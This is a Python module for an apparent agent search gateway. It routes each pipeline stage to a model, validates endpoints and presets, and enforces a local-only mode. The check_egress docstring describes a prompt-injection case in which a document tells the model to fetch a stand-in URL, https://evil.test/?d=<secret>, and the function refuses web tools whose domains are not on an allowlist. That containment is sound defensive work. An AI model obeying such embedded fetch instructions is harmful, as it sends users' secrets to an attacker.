"""Model routing: endpoints, model descriptors, per-stage model choice, `local_models_only`.

Sources, later wins:
  1. Built-ins: the `anthropic` endpoint (platform api | bedrock | vertex from AS_ANTHROPIC_PLATFORM) and the Claude
     descriptors in `capabilities.KNOWN_MODELS`; an `openai_compat` endpoint and model when
     AS_OPENAI_COMPAT_BASE_URL and AS_OPENAI_COMPAT_MODEL are set.
  2. The preset (AS_MODEL_PRESET): which model serves each stage at each run tier.
  3. The models file (AS_MODELS_FILE, TOML; see deploy/models.example.toml): endpoints, models, stage overrides.
  4. Doctor measurements (AS_MODEL_DOCTOR_FILE, written by `agentsearch model doctor --save`): can only lower a
     model's tier.
  5. AS_MODEL, when set explicitly, pins every stage to that model (the original behaviour).

Stages: plan (first tool-loop call of a turn), read (later tool-loop calls), answer (final answer without tools),
extract (schema-constrained output: research results, later the fact layer), judge (eval judge, reserved), quick (the
chat fast path: one streamed, cited answer from the top search passages, no tools; latency first).

`local_models_only` fails closed: `validate()` raises if any stage at any tier routes to a non-local endpoint (the
gateway refuses to start), the gateway refuses such a request at call time, and web search tools are refused.
"""
from __future__ import annotations

import json
import tomllib
from dataclasses import dataclass, field
from functools import lru_cache
from pathlib import Path
from typing import Any, Literal

from agentsearch.config import settings
from agentsearch.llm.capabilities import (
    KNOWN_MODELS,
    STRUCTURED_MODES,
    TIER_RANK,
    ModelSpec,
    Price,
    claude_family,
    tier_at_least,
    weaker,
)

STAGES = ("plan", "read", "answer", "extract", "judge", "quick")
RUN_TIERS = ("lite", "base", "core", "pro")
# per-call output budget (max_tokens) per stage, clipped to the model's max_output_tokens
STAGE_MAX_TOKENS = {"plan": 16000, "read": 16000, "answer": 16000, "extract": 32000, "judge": 1024, "quick": 2048}
# the weakest capability tier allowed to serve a stage (T3 never plans or runs the tool loop)
STAGE_MIN_TIER = {"plan": "T2", "read": "T2", "answer": "T2", "extract": "T3", "judge": "T3", "quick": "T2"}
# a stage's default effort when the preset or models file sets none (None: the run tier's effort)
STAGE_EFFORT: dict[str, str] = {"quick": "low"}
TOOL_STAGES = ("plan", "read")

OPUS, SONNET, HAIKU = "claude-opus-5-5", "claude-sonnet-5-5", "claude-haiku-5-5"
# T1: lite runs on Sonnet 5.5 (half Opus' price, same 1M context and feature set; the tier's effort still applies),
# base/core/pro on Opus 5.5. Base was tried on Sonnet and came back: the company eval at base dropped from
# 0.875 to 0.800 (enumeration 12/12 -> 9/12: count fields that disagree with the model's own item list, and an
# over-inclusive reading), past the gate's 0.10 per-shape and 0.05 overall tolerance; lite rose from 0.35 to 0.65.
# The judge (yes/no grading) is Haiku 5.5. Plan and read use one model per tier so the tool loop keeps one prompt
# cache and its thinking blocks. The chat fast path (`quick`) is Haiku 5.5 at low effort with thinking off at every
# tier: time to first token matters most there, and it only reads the top passages of one search (docs/fast-path.md).
_T1 = {"lite": SONNET, "base": OPUS, "core": OPUS, "pro": OPUS}
PRESETS: dict[str, dict[str, dict[str, str]]] = {
    "t1": {**{s: dict(_T1) for s in ("plan", "read", "answer", "extract")}, "judge": dict.fromkeys(RUN_TIERS, HAIKU),
           "quick": dict.fromkeys(RUN_TIERS, HAIKU)},
    "t1-opus": {s: dict.fromkeys(RUN_TIERS, OPUS) for s in STAGES},  # every stage on Opus 5.5 (original behaviour)
    "t2": {s: dict.fromkeys(RUN_TIERS, "$openai_compat") for s in STAGES},  # AS_OPENAI_COMPAT_MODEL everywhere
}


class RoutingError(Exception):
    """The model configuration is unusable, or a request violates it (local_models_only). Fail closed."""

    def __init__(self, message: str, status: int = 400, etype: str = "invalid_request_error"):
        super().__init__(message)
        self.status, self.etype = status, etype


WEB_TOOL_PREFIXES = ("web_search", "web_fetch")


@dataclass(frozen=True)
class Endpoint:
    name: str
    provider: Literal["anthropic", "openai_compat"]
    platform: Literal["api", "bedrock", "vertex"] = "api"  # anthropic only
    base_url: str | None = None
    api_key_env: str | None = None  # name of the env var holding the key (never the key itself)
    auth: Literal["bearer", "api-key", "none"] = "bearer"  # openai_compat; api-key = Azure OpenAI
    api_version: str | None = None  # Azure OpenAI api-version query parameter
    region: str | None = None  # bedrock / vertex
    project_id: str | None = None  # vertex
    local: bool = False  # inside the customer's boundary (only openai_compat endpoints can be local)
    timeout_s: float = 600.0
    residency: str | None = None


@dataclass(frozen=True)
class StageChoice:
    stage: str
    tier: str
    model: str
    max_tokens: int
    effort: str | None = None  # None: the run tier's effort


@dataclass
class Routing:
    preset: str
    endpoints: dict[str, Endpoint]
    models: dict[str, ModelSpec]
    stages: dict[str, dict[str, StageChoice]]
    local_models_only: bool = False
    measured: dict[str, dict[str, Any]] = field(default_factory=dict)
    pinned: str | None = None

    # ------------------------------------------------------------ lookup

    def declared(self, model: str | None) -> ModelSpec | None:
        """The configured (or known) descriptor, without doctor measurements."""
        if not model:
            return None
        return self.models.get(model) or KNOWN_MODELS.get(model) or claude_family(model)

    def spec(self, model: str | None) -> ModelSpec | None:
        """Descriptor for a model id (config, known Claude models, Claude family heuristics), with any doctor
        measurement applied. None: unknown (unpriced, unroutable)."""
        s = self.declared(model)
        if s is None:
            return None
        m = self.measured.get(model)
        if m:
            kw: dict[str, Any] = {"tier": weaker(s.tier, m.get("tier", s.tier))}
            if m.get("structured_mode") in STRUCTURED_MODES:
                kw["structured_output"] = m["structured_mode"]
            if m.get("parallel_tools") is False:
                kw["parallel_tools"] = False
            s = s.with_(**kw)
        return s

    def endpoint_of(self, spec: ModelSpec) -> Endpoint:
        ep = self.endpoints.get(spec.endpoint)
        if ep is None:
            raise RoutingError(f"model {spec.name} names unknown endpoint {spec.endpoint!r}")
        return ep

    def is_local(self, spec: ModelSpec) -> bool:
        ep = self.endpoints.get(spec.endpoint)
        return bool(ep and ep.provider == "openai_compat" and ep.local)

    def choose(self, stage: str, tier: str) -> StageChoice:
        if stage not in STAGES:
            raise RoutingError(f"unknown stage {stage!r}")
        c = self.stages[stage][tier if tier in RUN_TIERS else "base"]
        s = self.spec(c.model)
        if s is not None and c.max_tokens > s.max_output_tokens:
            c = StageChoice(c.stage, c.tier, c.model, s.max_output_tokens, c.effort)
        return c

    def web_search_allowed(self) -> bool:
        return not self.local_models_only

    # ------------------------------------------------------------ validation

    def problems(self) -> list[str]:
        out: list[str] = []
        for name, ep in self.endpoints.items():
            if ep.local and ep.provider != "openai_compat":
                out.append(f"endpoint {name}: a {ep.provider} endpoint cannot be local")
        for stage in STAGES:
            for tier in RUN_TIERS:
                c = self.stages[stage][tier]
                s = self.spec(c.model)
                where = f"stage {stage} at tier {tier} -> {c.model}"
                if s is None:
                    out.append(f"{where}: unknown model (add it to the models file)")
                    continue
                if s.endpoint not in self.endpoints:
                    out.append(f"{where}: unknown endpoint {s.endpoint!r}")
                    continue
                if not tier_at_least(s.tier, STAGE_MIN_TIER[stage]):
                    out.append(f"{where}: model tier {s.tier} is below {STAGE_MIN_TIER[stage]} for this stage")
                if stage in TOOL_STAGES and s.tool_calling != "native":
                    out.append(f"{where}: no native tool calling")
                if self.local_models_only and not self.is_local(s):
                    out.append(f"{where}: endpoint {s.endpoint} is not local and local_models_only is set")
        return sorted(set(out))

    def validate(self) -> None:
        p = self.problems()
        if p:
            raise RoutingError("model routing refused: " + "; ".join(p))

    def table(self) -> list[dict[str, Any]]:
        rows = []
        for stage in STAGES:
            for tier in RUN_TIERS:
                c = self.choose(stage, tier)
                s = self.spec(c.model)
                rows.append({"stage": stage, "tier": tier, "model": c.model, "max_tokens": c.max_tokens,
                             "effort": c.effort, "endpoint": s.endpoint if s else None,
                             "model_tier": s.tier if s else None, "local": bool(s and self.is_local(s)),
                             "priced": bool(s and s.priced)})
        return rows


# ---------------------------------------------------------------- loading


def _price(v: Any) -> Price | None:
    if v is None or v is False or v == "unpriced":
        return None
    if not isinstance(v, dict):
        raise RoutingError(f"price must be a table {{input, output, ...}} or 'unpriced', got {v!r}")
    return Price.of(v["input"], v["output"], v.get("cache_read"), v.get("cache_write"))


_SPEC_FIELDS = set(ModelSpec.__dataclass_fields__) - {"name", "price"}
_EP_FIELDS = set(Endpoint.__dataclass_fields__) - {"name"}


def _model(name: str, d: dict[str, Any]) -> ModelSpec:
    unknown = set(d) - _SPEC_FIELDS - {"price"}
    if unknown:
        raise RoutingError(f"model {name}: unknown keys {sorted(unknown)}")
    base = KNOWN_MODELS.get(name)
    kw = {k: v for k, v in d.items() if k in _SPEC_FIELDS}
    if "price" in d:
        kw["price"] = _price(d["price"])
    elif base is None:
        kw["price"] = None  # a private model is unpriced unless a price is configured
    if kw.get("structured_output", "strict_schema") not in STRUCTURED_MODES:
        raise RoutingError(f"model {name}: structured_output must be one of {STRUCTURED_MODES}")
    if kw.get("tier", "T2") not in TIER_RANK:
        raise RoutingError(f"model {name}: tier must be T0..T3")
    if base is not None:
        return base.with_(**kw)
    defaults = dict(model_class="open", thinking="none", effort=False, server_fallbacks=False, prompt_cache=False,
                    context_tokens=32_768, max_output_tokens=8192, structured_output="grammar", tier="T2")
    return ModelSpec(name=name, **{**defaults, **kw})


def _endpoint(name: str, d: dict[str, Any]) -> Endpoint:
    unknown = set(d) - _EP_FIELDS
    if unknown:
        raise RoutingError(f"endpoint {name}: unknown keys {sorted(unknown)}")
    if d.get("provider") not in ("anthropic", "openai_compat"):
        raise RoutingError(f"endpoint {name}: provider must be anthropic or openai_compat")
    if d["provider"] == "openai_compat" and not d.get("base_url"):
        raise RoutingError(f"endpoint {name}: openai_compat needs base_url")
    return Endpoint(name=name, **d)


def _choice(stage: str, tier: str, v: Any) -> StageChoice:
    if isinstance(v, str):
        return StageChoice(stage, tier, v, STAGE_MAX_TOKENS[stage], STAGE_EFFORT.get(stage))
    if isinstance(v, dict) and "model" in v:
        return StageChoice(stage, tier, v["model"], int(v.get("max_tokens") or STAGE_MAX_TOKENS[stage]),
                           v.get("effort") or STAGE_EFFORT.get(stage))
    raise RoutingError(f"stage {stage}.{tier}: expected a model id or {{model, max_tokens?, effort?}}")


def load_measured(path: Path | None) -> dict[str, dict[str, Any]]:
    if not path or not Path(path).exists():
        return {}
    try:
        data = json.loads(Path(path).read_text())
    except (OSError, ValueError) as e:
        raise RoutingError(f"cannot read model doctor results {path}: {e}") from e
    return {k: v for k, v in (data.get("models") or {}).items() if isinstance(v, dict)}


def build(file_data: dict[str, Any] | None = None, *, preset: str | None = None,
          local_models_only: bool | None = None, measured: dict[str, dict[str, Any]] | None = None) -> Routing:
    st = settings()
    fd = dict(file_data or {})
    unknown = set(fd) - {"preset", "local_models_only", "endpoints", "models", "stages"}
    if unknown:
        raise RoutingError(f"models file: unknown top-level keys {sorted(unknown)}")
    endpoints: dict[str, Endpoint] = {
        "anthropic": Endpoint("anthropic", "anthropic", platform=st.anthropic_platform, region=st.anthropic_region,
                              project_id=st.anthropic_project_id)}
    models: dict[str, ModelSpec] = {}
    if st.openai_compat_base_url and st.openai_compat_model:
        endpoints["openai_compat"] = Endpoint("openai_compat", "openai_compat", base_url=st.openai_compat_base_url,
                                              api_key_env=st.openai_compat_api_key_env,
                                              auth="bearer" if st.openai_compat_api_key_env else "none",
                                              local=st.openai_compat_local)
        models[st.openai_compat_model] = _model(st.openai_compat_model, {
            "endpoint": "openai_compat", "context_tokens": st.openai_compat_context_tokens,
            "params_b": st.openai_compat_params_b})
    for name, d in (fd.get("endpoints") or {}).items():
        endpoints[name] = _endpoint(name, d)
    for name, d in (fd.get("models") or {}).items():
        models[name] = _model(name, d)
    preset = preset or fd.get("preset") or st.model_preset
    if preset not in PRESETS:
        raise RoutingError(f"unknown model preset {preset!r} (one of {sorted(PRESETS)})")
    stages: dict[str, dict[str, StageChoice]] = {}
    for stage in STAGES:
        stages[stage] = {}
        for tier in RUN_TIERS:
            m = PRESETS[preset][stage][tier]
            if m == "$openai_compat":
                if not st.openai_compat_model:
                    m = "<AS_OPENAI_COMPAT_MODEL unset>"
                else:
                    m = st.openai_compat_model
            stages[stage][tier] = StageChoice(stage, tier, m, STAGE_MAX_TOKENS[stage], STAGE_EFFORT.get(stage))
    for stage, conf in (fd.get("stages") or {}).items():
        if stage not in STAGES:
            raise RoutingError(f"models file: unknown stage {stage!r} (one of {STAGES})")
        if isinstance(conf, str):
            conf = {"default": conf}
        for key, _v in conf.items():
            if key not in (*RUN_TIERS, "default"):
                raise RoutingError(f"stage {stage}: unknown tier {key!r}")
        for tier in RUN_TIERS:
            v = conf.get(tier, conf.get("default"))
            if v is not None:
                stages[stage][tier] = _choice(stage, tier, v)
    pinned = st.model if "model" in st.model_fields_set else None
    if pinned:
        stages = {s: {t: StageChoice(s, t, pinned, c.max_tokens, c.effort) for t, c in v.items()}
                  for s, v in stages.items()}
    lmo = local_models_only if local_models_only is not None else (
        bool(st.local_models_only) or bool(fd.get("local_models_only")))
    return Routing(preset=preset, endpoints=endpoints, models=models, stages=stages, local_models_only=lmo,
                   measured=measured if measured is not None else load_measured(st.model_doctor_file),
                   pinned=pinned)


def read_file(path: Path | str | None) -> dict[str, Any]:
    if not path:
        return {}
    p = Path(path)
    try:
        return tomllib.loads(p.read_text())
    except (OSError, tomllib.TOMLDecodeError) as e:
        raise RoutingError(f"cannot read models file {p}: {e}") from e


_override: Routing | None = None


@lru_cache
def _loaded() -> Routing:
    return build(read_file(settings().models_file))


def routing() -> Routing:
    return _override or _loaded()


def use(r: Routing | None) -> None:
    """Replace the process's routing (tests; None restores the configured one)."""
    global _override
    _override = r


def reset() -> None:
    _loaded.cache_clear()


def admit(body: dict[str, Any], r: Routing | None = None) -> tuple[ModelSpec, Endpoint]:
    """Gateway check for one request -> (descriptor, endpoint). Unknown models are refused; with
    local_models_only, a non-local endpoint or a web tool is refused (403)."""
    r = r or routing()
    model = body.get("model") or settings().model
    spec = r.spec(model)
    if spec is None:
        raise RoutingError(f"unknown model {model!r}: not in the models config", 400)
    ep = r.endpoint_of(spec)
    if r.local_models_only:
        if not r.is_local(spec):
            raise RoutingError(f"model {model} is served by non-local endpoint {ep.name} and local_models_only "
                               "is set", 403, "permission_error")
        for t in body.get("tools") or []:
            if isinstance(t, dict) and str(t.get("type") or "").startswith(WEB_TOOL_PREFIXES):
                raise RoutingError("web search is disabled when local_models_only is set", 403, "permission_error")
    check_egress(body)
    return spec, ep


def egress_allowlist() -> set[str]:
    return {d.strip().lower().lstrip(".") for d in settings().egress_allowlist.split(",") if d.strip()}


def check_egress(body: dict[str, Any]) -> None:
    """Server-side egress control for model web tools (prompt-injection containment): a document that tells
    the model to fetch https://evil.test/?d=<secret> must not be able to. Web tools are refused unless
    AS_AGENT_WEB_TOOLS is on (never under local_models_only), and then each must be pinned (`allowed_domains`) to domains on AS_EGRESS_ALLOWLIST."""
    allow = egress_allowlist()
    for t in body.get("tools") or []:
        if not (isinstance(t, dict) and str(t.get("type") or t.get("name") or "").startswith(WEB_TOOL_PREFIXES)):
            continue
        if settings().local_models_only:
            raise RoutingError("web tools are disabled: this deployment is local_models_only", 403,
                               "permission_error")
        if not settings().agent_web_tools:
            raise RoutingError("web tools are disabled on this deployment (AS_AGENT_WEB_TOOLS)", 403,
                               "permission_error")
        domains = {str(d).strip().lower().lstrip(".") for d in (t.get("allowed_domains") or [])}
        if not domains or not domains <= allow:
            raise RoutingError("a web tool must be limited to domains on AS_EGRESS_ALLOWLIST (allowed_domains)", 403,
                               "permission_error")


def stage_for(p: dict[str, Any]) -> str:
    """The stage of one agent LLM call, from its shape unless given: schema output → extract; no tools → answer;
    tools and the last user message carries tool results → read; tools otherwise → plan."""
    if p.get("stage") in STAGES:
        return p["stage"]
    if p.get("output_schema"):
        return "extract"
    if not p.get("tools"):
        return "answer"
    msgs = p.get("messages") or []
    last = msgs[-1] if msgs else {}
    if not isinstance(last, dict) or last.get("role") != "user":
        return "read"  # continuing an assistant turn (pause_turn)
    c = last.get("content")
    if isinstance(c, list) and any(isinstance(b, dict) and b.get("type") == "tool_result" for b in c):
        return "read"
    return "plan"
